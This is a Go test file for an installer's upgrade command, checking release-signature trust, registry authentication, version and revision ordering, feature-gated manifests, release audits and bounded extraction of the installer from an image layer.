func TestUpgradeVersionTrustsTheRunInstallersKeysToo(t *testing.T) {
	t.Parallel()
	k := testutil.NewKeySigner(t)
	p := published(t, spec.Provider{Name: "none"}, nil)
	p.runKeys = map[string][]byte{"release.pub": k.PEM}
	p.publish("2.0.0", 1, nil, nil)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "is not signed by a key this install trusts") {
		t.Fatalf("unsigned: %v", err)
	}
	p.signRelease("2.0.0-1", k)
	if err := p.upgradeTo("2.0.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("%v\n%s", err, p.log)
	}
}

// When the install's release carries keys, they alone decide: an installer run that carries an
// older key (one a later release dropped) does not bring it back.
func TestUpgradeVersionTrustsTheKeptKeysOverTheRunInstallers(t *testing.T) {
	t.Parallel()
	dropped, current := testutil.NewKeySigner(t), testutil.NewKeySigner(t)
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, payload.Files{payload.KeysDir + "release.pub": current.PEM})
	p.runKeys = map[string][]byte{"release.pub": dropped.PEM}
	p.publish("2.0.0", 1, nil, nil)
	p.signRelease("2.0.0-1", dropped)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "is not signed by a key this install trusts") {
		t.Fatalf("signed by a dropped key: %v", err)
	}
	if !strings.Contains(p.log.String(), "passed over: notes 2.0.0 (revision 1, 2.0.0-1)") {
		t.Errorf("the refused revision is not logged:\n%s", p.log)
	}
}

func TestUpgradeVersionFailsWhenTheSignaturesCannotBeRead(t *testing.T) {
	t.Parallel()
	k := testutil.NewKeySigner(t)
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, payload.Files{payload.KeysDir + "release.pub": k.PEM})
	p.publish("2.0.0", 1, nil, nil)
	p.signRelease("2.0.0-1", k)
	p.down.Store(true) // the signatures' fallback tag cannot be read
	err := p.upgradeTo("2.0.0", nil, nil)
	if err == nil || !strings.Contains(err.Error(), "its signature could not be checked") || errors.Is(err, sigverify.ErrUnsigned) {
		t.Fatalf("got %v", err)
	}
	if len(p.ran) != 0 {
		t.Fatalf("ran %q", p.ran)
	}
}

func TestUpgradeVersionKeepsTheInstallerThatFailed(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	p.publish("2.0.0", 1, nil, nil)
	in := p.installer(nil)
	in.O.Exec = func(context.Context, string, []string) error { return ExitCode(3) }
	err := in.UpgradeTo(context.Background(), "2.0.0", nil)
	if err != ExitCode(3) {
		t.Fatalf("%v", err)
	}
	kept, _ := filepath.Glob(filepath.Join(p.dir, NextDir+"-*", "notes-stow"))
	if len(kept) != 1 || !strings.Contains(p.log.String(), "the fetched installer is kept: "+kept[0]) {
		t.Fatalf("%v\n%s", kept, p.log)
	}
	if fi, err := os.Stat(filepath.Dir(kept[0])); err != nil || fi.Mode().Perm() != 0o700 {
		t.Fatalf("%v %v", fi, err)
	}
}

func TestUpgradeVersionNeedsAnInstallThatPulls(t *testing.T) {
	t.Parallel()
	e := newEnv(t)
	for _, k := range []string{"api", "web", "postgres", "front", "chown"} {
		e.docker.loaded["ghcr.io/acme/notes/notes-"+k+":1.0.0"] = config
	}
	if err := e.install(func(o *Options) { o.Offline = true }); err != nil {
		t.Fatal(err)
	}
	err := e.installer(nil).UpgradeTo(context.Background(), "2.0.0", nil)
	if err == nil || !strings.Contains(err.Error(), "made with --offline") {
		t.Fatalf("%v", err)
	}
	// The same release again: no hint at --version, which this install cannot use.
	if err := e.upgrade(nil); err != nil || !strings.Contains(e.out.String(), "already runs") || strings.Contains(e.out.String(), "--version") {
		t.Fatalf("%v\n%s", err, e.out)
	}
	p := installed(t)
	if err := p.upgrade(nil); err != nil || !strings.Contains(p.out.String(), "upgrade --version V --dir") {
		t.Fatalf("%v\n%s", err, p.out)
	}
}

func TestUpgradeVersionReadsWithThePullAccount(t *testing.T) {
	t.Parallel()
	basic := func(u, p string) string { return "Basic " + base64.StdEncoding.EncodeToString([]byte(u+":"+p)) }
	pull := spec.Provider{Name: "token", Config: map[string]any{"user": "reader", "token_env": "NOTES_PULL_TOKEN"}}
	for _, c := range []struct {
		env, want string
	}{
		{"", basic("baked", "baked-pw")},
		{"from-env", basic("reader", "from-env")},
	} {
		p := published(t, pull, &payload.Account{User: "baked", Password: "baked-pw"})
		p.vars["NOTES_PULL_TOKEN"] = c.env
		p.publish("2.0.0", 1, nil, nil)
		p.auth = nil
		if err := p.upgradeTo("2.0.0", nil, nil); err != nil {
			t.Fatalf("%v\n%s", err, p.log)
		}
		// The in-process registry asks for no login, so the account is sent as basic auth.
		if !slices.Contains(p.auth, c.want) || slices.ContainsFunc(p.auth, func(a string) bool { return a != "" && a != c.want }) {
			t.Errorf("env %q: auth %q, want %q", c.env, p.auth, c.want)
		}
	}
}

// layerOf is a layer holding entries.
type layerOf []*tar.Header

func (l layerOf) Uncompressed() (io.ReadCloser, error) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, h := range l {
		_ = tw.WriteHeader(h)
		_, _ = tw.Write(make([]byte, h.Size))
	}
	_ = tw.Close()
	return io.NopCloser(&buf), nil
}

func TestExtractTakesOneRegularFileWithinBounds(t *testing.T) {
	// The bound is the one file an installer image holds (installerbin.MaxFile): an executable
	// installerbin bounds with the largest payload.
	if maxInstaller != installerbin.MaxFile {
		t.Fatalf("maxInstaller is %d, an installer image's file is up to %d", maxInstaller, installerbin.MaxFile)
	}
	old := maxInstaller
	maxInstaller = 8
	t.Cleanup(func() { maxInstaller = old })
	reg := func(n string, size int64) *tar.Header {
		return &tar.Header{Name: n, Size: size, Mode: 0o755, Typeflag: tar.TypeReg}
	}
	for _, c := range []struct {
		l    layerOf
		want string
	}{
		{layerOf{reg("x", 1), reg("notes-stow", 8)}, ""},
		{layerOf{reg("notes-stow", 9)}, "more than 8"},
		{layerOf{reg("notes-stow", 1), reg("notes-stow", 1)}, "not one regular file"},
		{layerOf{{Name: "notes-stow", Typeflag: tar.TypeSymlink, Linkname: "/bin/sh"}}, "not one regular file"},
		{layerOf{reg("x", 1)}, "no notes-stow"},
	} {
		dst := filepath.Join(t.TempDir(), "notes-stow")
		err := extract(c.l, "notes-stow", dst)
		if c.want == "" {
			fi, serr := os.Stat(dst)
			if err != nil || serr != nil || fi.Size() != 8 || fi.Mode().Perm() != 0o700 {
				t.Errorf("%v %v %v", err, serr, fi)
			}
		} else if err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%v, want %q", err, c.want)
		}
	}
}

// A parent's flag given to the subcommand is given again: `k8s --namespace` to `k8s upgrade`.
func TestPassedGivesAParentsFlagsAgain(t *testing.T) {
	t.Parallel()
	var got []string
	k := &cobra.Command{Use: "k8s"}
	k.PersistentFlags().String("namespace", "x", "")
	up := &cobra.Command{Use: "upgrade", RunE: func(cmd *cobra.Command, _ []string) error { got = passed(cmd, "version"); return nil }}
	up.Flags().String("version", "", "")
	k.AddCommand(up)
	k.SetArgs([]string{"--namespace", "prod", "upgrade", "--version", "2.0.0"})
	if err := k.Execute(); err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(got, []string{"--namespace=prod"}) {
		t.Errorf("passed %q", got)
	}
}

func TestPassedGivesTheFlagsAgain(t *testing.T) {
	t.Parallel()
	var sets []string
	var to, answers string
	var noInput bool
	cmd := &cobra.Command{Use: "upgrade", RunE: func(*cobra.Command, []string) error { return nil }}
	cmd.Flags().String("dir", "", "")
	cmd.Flags().StringVar(&to, "version", "", "")
	cmd.Flags().StringArrayVar(&sets, "set", nil, "")
	cmd.Flags().StringVar(&answers, "answers", "", "")
	cmd.Flags().BoolVar(&noInput, "no-input", false, "")
	cmd.Flags().Bool("dry-run", false, "")
	cmd.SetArgs([]string{"--version", "2.0.0", "--dir", "/x", "--set", "A=b,c", "--set", "D=", "--no-input", "--answers", "a.yaml"})
	if err := cmd.Execute(); err != nil {
		t.Fatal(err)
	}
	got := passed(cmd, "version")
	want := []string{"--answers=a.yaml", "--no-input=true", "--set=A=b,c", "--set=D="}
	if !slices.Equal(got, want) {
		t.Fatalf("%q, want %q", got, want)
	}
}

func TestUpgradeVersionReadsWithTheDockerLoginOrAnonymously(t *testing.T) {
	cfg := t.TempDir()
	t.Setenv("DOCKER_CONFIG", cfg)
	login := "Basic " + base64.StdEncoding.EncodeToString([]byte("operator:pw"))
	for _, c := range []struct {
		pull   spec.Provider
		want   string
		mirror bool
	}{
		{spec.Provider{Name: "none"}, "", false},
		{spec.Provider{Name: "none"}, login, true},
		{spec.Provider{Name: "token", Config: map[string]any{"user": "reader", "token_env": "NOTES_PULL_TOKEN"}}, login, false},
	} {
		p := published(t, c.pull, nil)
		if c.mirror { // the install pulls from a mirror: the project's own prefix is elsewhere
			p.own = "registry.example/acme/notes"
			p.r, p.self = p.publish("1.0.0", 1, nil, nil)
			_ = os.RemoveAll(p.dir)
			if err := p.install(func(o *Options) { o.Registry = p.prefix }); err != nil {
				t.Fatal(err)
			}
		}
		host, _, _ := strings.Cut(p.prefix, "/")
		_ = os.WriteFile(filepath.Join(cfg, "config.json"), []byte(`{"auths":{"`+host+`":{"auth":"`+strings.TrimPrefix(login, "Basic ")+`"}}}`), 0o600)
		p.publish("2.0.0", 1, nil, nil)
		p.auth = nil
		if err := p.upgradeTo("2.0.0", nil, nil); err != nil {
			t.Fatalf("%v\n%s", err, p.log)
		}
		// The client pings the registry anonymously first.
		if (c.want != "" && !slices.Contains(p.auth, c.want)) || slices.ContainsFunc(p.auth, func(a string) bool { return a != "" && a != c.want }) {
			t.Errorf("%s: auth %q, want %q", c.pull.Name, p.auth, c.want)
		}
	}
}

func TestUpgradeVersionReadsOnlyWhatCanBeARelease(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	two, _ := p.publish("2.0.0", 1, nil, nil)
	for _, tag := range []string{"stable", "latest", "sha256-" + strings.Repeat("a", 64) + ".sig"} {
		p.putRelease(tag, two.Manifest)
	}
	p.paths = nil
	if err := p.upgradeTo("2.0.0", nil, nil); err != nil {
		t.Fatalf("%v\n%s", err, p.log)
	}
	for _, path := range p.paths {
		if strings.Contains(path, "/notes-release/manifests/") && !strings.HasSuffix(path, "-1") {
			t.Errorf("read %s", path)
		}
	}
}

func TestUpgradeVersionTakesAnySpellingTheSchemeHoldsEqual(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	regex := func(m *release.Manifest) {
		m.Scheme = release.Scheme{Provider: "regex", Config: map[string]any{"pattern": `(?P<maj>\d+)\.(?P<min>\d+)(\.\d+)?`, "order": []any{"maj:int", "min:int"}}}
	}
	first, _ := p.publish("2.01", 1, regex, nil)
	want, _ := p.publish("2.1", 1, regex, nil)
	in := p.installer(nil)
	var got string
	in.O.Exec = func(_ context.Context, exe string, _ []string) error {
		files, err := payload.Read(exe)
		if err != nil {
			return err
		}
		r, err := Load(files)
		if err != nil {
			return err
		}
		got = r.Manifest.Tag
		return nil
	}
	for v, want := range map[string]string{"2.1": want.Manifest.Tag, "2.01": first.Manifest.Tag, "02.1": first.Manifest.Tag} {
		got = ""
		// The spelling asked wins between equal revisions; else the first tag in sorted order.
		if err := in.UpgradeTo(context.Background(), v, nil); err != nil || got != want {
			t.Errorf("%s: %v: ran %q, want %q", v, err, got, want)
		}
	}
}

func TestUpgradeVersionToAnEarlierRevisionIsRefused(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	p.publish("1.0.0", 2, nil, nil)
	if err := p.upgradeTo("1.0.0", nil, nil); err != nil {
		t.Fatalf("%v\n%s", err, p.log)
	}
	if get(p.readEnv(), "STOWAGE_REVISION") != "2" {
		t.Fatal("not on revision 2")
	}
	p.publish("1.0.0", 2, nil, &release.Yank{Reason: "bad", Date: time.Now()})
	p.ran = nil
	err := p.upgradeTo("1.0.0", nil, nil)
	if err == nil || !strings.Contains(err.Error(), "runs notes 1.0.0 (revision 2), after notes 1.0.0 (revision 1)") || len(p.ran) != 0 {
		t.Fatalf("%v, ran %q", err, p.ran)
	}
}

func TestUpgradeVersionFailsOnAManifestItCannotRead(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name string
		put  func(p *pubEnv)
	}{
		{"newer format", func(p *pubEnv) {
			ref, _ := registry.New(authn.NewMultiKeychain()).Tag(p.prefix+"/notes-release", "2.0.0-2")
			if _, err := registry.New(authn.NewMultiKeychain()).PutArtifact(context.Background(), ref, registry.Artifact{Type: release.MediaType, Data: []byte(`{"schemaVersion": 9}`)}); err != nil {
				t.Fatal(err)
			}
		}},
		{"unknown scheme", func(p *pubEnv) {
			p.publish("2.0.0", 2, func(m *release.Manifest) { m.Scheme = release.Scheme{Provider: "lunar"} }, nil)
		}},
	} {
		p := published(t, spec.Provider{Name: "none"}, nil)
		p.publish("2.0.0", 1, nil, nil) // readable, but perhaps not V's latest revision
		c.put(p)
		err := p.upgradeTo("2.0.0", nil, nil)
		if err == nil || !strings.Contains(err.Error(), "release manifest 2.0.0-2 could not be read (from another Stowage?") || len(p.ran) != 0 {
			t.Errorf("%s: %v, ran %q", c.name, err, p.ran)
		}
	}
}

// A release manifest that cannot be read fails the channel's read with its own error, and cancels
// the reads still under way: a manifest that cannot be read could be the one looked for.
func TestReadChannelFailsOnTheFirstUnreadableManifest(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	for v := range 12 {
		p.publish(fmt.Sprintf("1.%d.0", v+1), 1, nil, nil)
	}
	tag := "1.5.0-1"
	p.downFor.Store(&tag)
	c := registry.New(authn.NewMultiKeychain())
	_, err := readChannel(context.Background(), c, p.prefix, "notes", "stable")
	if err == nil || errors.Is(err, context.Canceled) || !strings.Contains(err.Error(), "denied") {
		t.Fatalf("%v", err)
	}
}

// Under a `command` scheme, which an installer cannot run, `upgrade --version` to another version
// is refused unless --unordered; the same version as written is not, and the release's own plain
// upgrade is never refused so.
func TestUpgradeVersionUnderACommandScheme(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	command := func(m *release.Manifest) {
		m.Scheme = release.Scheme{Provider: "command", Config: map[string]any{"cmd": []any{"./scheme.sh"}}}
	}
	p.publish("2.0.0", 1, command, nil)
	p.publish("1.0.0", 2, command, nil)
	run := func(v string, unordered bool) error {
		in := p.installer(func(o *Options) { o.Unordered = unordered })
		in.O.Exec = func(ctx context.Context, exe string, args []string) error {
			p.ran = append(p.ran, args)
			files, err := payload.Read(exe)
			if err != nil {
				return err
			}
			r, err := Load(files)
			if err != nil {
				return err
			}
			next := p.installer(nil) // the fetched release's plain upgrade, without --unordered
			next.R, next.O.Self = r, exe
			return next.Upgrade(ctx)
		}
		return in.UpgradeTo(context.Background(), v, nil)
	}
	err := run("2.0.0", false)
	if r, ok := Refusal(err); !ok || !strings.Contains(r.Reason, "own command, which runs only where the project publishes") ||
		r.Fix != "run the same command again with --unordered added (only if you checked 2.0.0 comes after 1.0.0), or a plain upgrade (the channel's release)" || len(p.ran) != 0 {
		t.Fatalf("%v, ran %q", err, p.ran)
	}
	// The same version as written: its revisions are ordered, nothing refused.
	if err := run("1.0.0", false); err != nil || len(p.ran) != 1 || get(p.readEnv(), "STOWAGE_REVISION") != "2" {
		t.Fatalf("1.0.0 revision 2: %v, ran %q\n%s", err, p.ran, p.log)
	}
	if err := run("2.0.0", true); err != nil || len(p.ran) != 2 || get(p.readEnv(), "STOWAGE_PROJECT_VERSION") != "2.0.0" {
		t.Fatalf("--unordered: %v, ran %q\n%s", err, p.ran, p.log)
	}
}

// The refusals of --unordered say what the verb does: an upgrade follows the channel and moves to
// the version, a crossing installs the channel's release and wipes the data.
func TestTheUnorderedRefusalsNameWhatTheVerbDoes(t *testing.T) {
	t.Parallel()
	const alone = "--unordered is for --version: %s, which ship moves only to a release the scheme orders after it"
	const order = "notes orders its versions with its own command, which runs only where the project publishes, never in an installer: whether 2.0.0 comes after 1.0.0, which the install runs, is not known here: %s"
	for verb, want := range map[string][2]string{
		"upgrade":       {"a plain upgrade follows the channel", "--unordered upgrades to it once you know it does"},
		"k8s upgrade":   {"a plain k8s upgrade follows the channel", "--unordered upgrades to it once you know it does"},
		verbNewBaseline: {"a plain reset-db --new-baseline installs the channel's release", "--unordered wipes the data and installs it once you know it comes after"},
	} {
		err := unorderedAlone(verb)
		if r, _ := Refusal(err); err.Error() != fmt.Sprintf(alone, want[0]) || r.Fix != "leave out --unordered, or give --version" {
			t.Errorf("%s alone: %v (fix %q)", verb, err, r.Fix)
		}
		err = unorderedRefusal("notes", "2.0.0", "1.0.0", verb, "")
		if r, _ := Refusal(err); err.Error() != fmt.Sprintf(order, want[1]) ||
			r.Fix != "run the same command again with --unordered added (only if you checked 2.0.0 comes after 1.0.0), or a plain "+verb+" (the channel's release)" {
			t.Errorf("%s: %v (fix %q)", verb, err, r.Fix)
		}
	}
}

// --unordered is for --version: a plain upgrade follows the channel.
func TestUnorderedWithoutVersionIsRefused(t *testing.T) {
	t.Parallel()
	r, self := testInstaller(t, "1.0.0")
	for _, args := range [][]string{{"upgrade", "--unordered", "--dir", t.TempDir()}, {"k8s", "upgrade", "--unordered"}} {
		cmd := Command(r, self, io.Discard, io.Discard)
		cmd.SetArgs(args)
		if err := cmd.Execute(); err == nil || !strings.Contains(err.Error(), "--unordered is for --version") {
			t.Errorf("%q: %v", args, err)
		}
	}
}

// upgrade --version to a release needing a feature this installer lacks is its refusal, before
// anything runs, naming the Stowage that reads it.
func TestUpgradeVersionRefusesAReleaseNeedingAFeatureItLacks(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	ref, _ := registry.New(authn.NewMultiKeychain()).Tag(p.prefix+"/notes-release", "2.0.0-1")
	if _, err := registry.New(authn.NewMultiKeychain()).PutArtifact(context.Background(), ref, registry.Artifact{Type: release.MediaType,
		Data: []byte(`{"schemaVersion": 2, "needs": ["a-later-feature"], "stowage_version": "9.1.0", "a_later_field": 1}`)}); err != nil {
		t.Fatal(err)
	}
	p.ran = nil
	err := p.upgradeTo("2.0.0", nil, nil)
	r, refused := ExitRefusal(err)
	if !refused || !strings.Contains(err.Error(), "the release needs a-later-feature") || !strings.Contains(r.Fix, "Stowage 9.1.0 or later") || len(p.ran) != 0 {
		t.Errorf("refused %v (%q): %v, ran %q", refused, r.Fix, err, p.ran)
	}
}

// A plain upgrade meeting a later revision it cannot read for want of a feature fails (exit 3 at
// the command), never says the install runs the latest release.
func TestAPlainUpgradeFailsOnARevisionNeedingAFeatureItLacks(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	ref, _ := registry.New(authn.NewMultiKeychain()).Tag(p.prefix+"/notes-release", "1.0.0-2")
	if _, err := registry.New(authn.NewMultiKeychain()).PutArtifact(context.Background(), ref, registry.Artifact{Type: release.MediaType,
		Data: []byte(`{"schemaVersion": 2, "needs": ["a-later-feature"], "stowage_version": "9.1.0"}`)}); err != nil {
		t.Fatal(err)
	}
	in := p.installer(nil)
	in.R = p.r
	done, err := in.UpgradeRevision(context.Background(), nil)
	if _, inside := Refusal(err); done || err == nil || inside || !strings.Contains(err.Error(), "the release needs a-later-feature") {
		t.Fatalf("%v %v (a refusal inside the run: %v)", done, err, inside)
	}
	if r, ok := ExitRefusal(err); !ok || !strings.Contains(r.Fix, "Stowage 9.1.0 or later") {
		t.Errorf("at the command: %v %q", ok, r.Fix)
	}
}

// An installer's own manifest needing a feature this one lacks is that installer's to run: a
// failure, never a refusal naming another Stowage.
func TestAnInstallersOwnManifestNeedingAFeatureFails(t *testing.T) {
	t.Parallel()
	_, err := payloadRelease(payload.Files{payload.Release: []byte(`{"schemaVersion": 2, "needs": ["a-later-feature"], "stowage_version": "9.1.0"}`)})
	if _, ok := ExitRefusal(err); err == nil || ok || !strings.Contains(err.Error(), "needs a-later-feature, which this installer does not read: run that installer") {
		t.Errorf("%v (refused %v)", err, ok)
	}
}

// A release needing a feature this build lacks is never passed over as another Stowage's format:
// the channel's read fails on it, so a mirror's yanks, a seed's channel and a disk set's pointer
// fail closed; the host daemon answers it refused, with the fix.
func TestAReleaseNeedingAFeatureFailsTheChannelsRead(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	ref, _ := registry.New(authn.NewMultiKeychain()).Tag(p.prefix+"/notes-release", "1.0.0-2")
	if _, err := registry.New(authn.NewMultiKeychain()).PutArtifact(context.Background(), ref, registry.Artifact{Type: release.MediaType,
		Data: []byte(`{"schemaVersion": 2, "needs": ["a-later-feature"], "stowage_version": "9.1.0"}`)}); err != nil {
		t.Fatal(err)
	}
	read, err := readChannel(context.Background(), registry.New(authn.NewMultiKeychain()), p.prefix, "notes", "stable")
	if err == nil {
		err = read.failed()
	}
	if !errors.As(err, new(*release.NeedsError)) || errors.As(err, new(foreignManifest)) {
		t.Errorf("the channel's read: %v", err)
	}
	r, ok := Refusal(failAs(http.StatusBadGateway, err))
	if !ok || r.Fix != "upgrade the VM first to a release Stowage 9.1.0 or later published that this VM still reads (upgrade --version <it>), then to this one" {
		t.Errorf("the daemon's answer: refused %v, fix %q", ok, r.Fix)
	}
}

// An audit of the release an install runs, or an installer carries, takes its installer's digest
// from the manifest under its own tag (signed by a trusted key, the same build) when its own copy
// names none: the installer's SBOM and its gate record are on that digest. Unsigned, another
// build, or another artifact: it goes on without them, logged — but --fail-on gate, which needs
// the record, fails. Yanked since, or beside a tag that does not read, it is taken.
func TestAnAuditReadsTheReleasesInstallerFromItsPublishedManifest(t *testing.T) {
	t.Parallel()
	k := testutil.NewKeySigner(t)
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, payload.Files{payload.KeysDir + "release.pub": k.PEM})
	in := p.installer(nil)
	src, err := in.auditRelease(context.Background(), AuditOptions{})
	if err != nil || src.m.Artifacts.Installer != "" {
		t.Fatalf("an unsigned release: %v, installer %q", err, src.m.Artifacts.Installer)
	}
	if !strings.Contains(p.log.String(), "the installer is not audited, and no gate record is read") {
		t.Errorf("not logged:\n%s", p.log)
	}
	if _, err := in.auditRelease(context.Background(), AuditOptions{Gate: true}); err == nil || !strings.Contains(err.Error(), "--fail-on gate: notes 1.0.0 (revision 1) as published in ") {
		t.Fatalf("--fail-on gate, unsigned: %v", err)
	}
	if p.r.Manifest.Artifacts.Installer != "" {
		t.Fatal("the installer's own release was changed")
	}
	// The cases below are the published manifest, read back, put again changed and signed.
	c := registry.New(authn.NewMultiKeychain())
	orig, _, err := readRelease(context.Background(), c, p.prefix+"/notes-release", "1.0.0-1")
	if err != nil || orig == nil || orig.Artifacts.Installer == "" {
		t.Fatalf("the published manifest: %v", err)
	}
	put := func(f func(m *release.Manifest)) {
		m := *orig
		m.Artifacts.Images = maps.Clone(orig.Artifacts.Images)
		f(&m)
		p.putRelease("1.0.0-1", &m)
		p.signRelease("1.0.0-1", k)
	}
	// Yanked since it was installed, with an OpenTofu package (which only the published
	// manifest's annotations carry), beside a tag of another release that does not read.
	tofu := "sha256:" + strings.Repeat("d", 64)
	put(func(m *release.Manifest) {
		m.Yanked, m.Artifacts.OpenTofu = &release.Yank{Reason: "a finding", Date: time.Now()}, tofu
	})
	if full, _, err := readRelease(context.Background(), c, p.prefix+"/notes-release", "1.0.0-1"); err != nil || full.Artifacts.OpenTofu != tofu || full.Yanked == nil {
		t.Fatalf("the published manifest carries no OpenTofu package or yank (%v): the case proves nothing", err)
	}
	p.publish("2.0.0", 1, nil, nil)
	unread := "2.0.0-1"
	p.downFor.Store(&unread)
	src, err = in.auditRelease(context.Background(), AuditOptions{Gate: true})
	if err != nil || src.m.Artifacts.Installer != orig.Artifacts.Installer || src.m.Yanked != nil {
		t.Fatalf("signed, yanked since, with an OpenTofu package: %v, %+v", err, src.m)
	}
	// On an operator's machine (no install there), the installer's own release: read, not changed.
	op := p.installer(func(o *Options) { o.Dir = t.TempDir() })
	if src, err := op.auditRelease(context.Background(), AuditOptions{Gate: true}); err != nil || src.m.Artifacts.Installer != orig.Artifacts.Installer || op.R.Manifest.Artifacts.Installer != "" {
		t.Fatalf("on an operator's machine: %v, installer %q, its own release's %q", err, src.m.Artifacts.Installer, op.R.Manifest.Artifacts.Installer)
	}
	for what, c := range map[string]struct {
		f    func(*release.Manifest)
		want string
	}{
		"another build":    {func(m *release.Manifest) { m.Inputs = "sha256:" + strings.Repeat("b", 64) }, "is another build"},
		"another artifact": {func(m *release.Manifest) { m.Artifacts.Images["web"] = "sha256:" + strings.Repeat("c", 64) }, "is another build"},
		"no installer":     {func(m *release.Manifest) { m.Artifacts.Installer = "" }, "names no installer"},
	} {
		put(c.f)
		if _, err := in.auditRelease(context.Background(), AuditOptions{Gate: true}); err == nil || !strings.Contains(err.Error(), "the manifest under 1.0.0-1 "+c.want) {
			t.Fatalf("%s: %v", what, err)
		}
	}
}
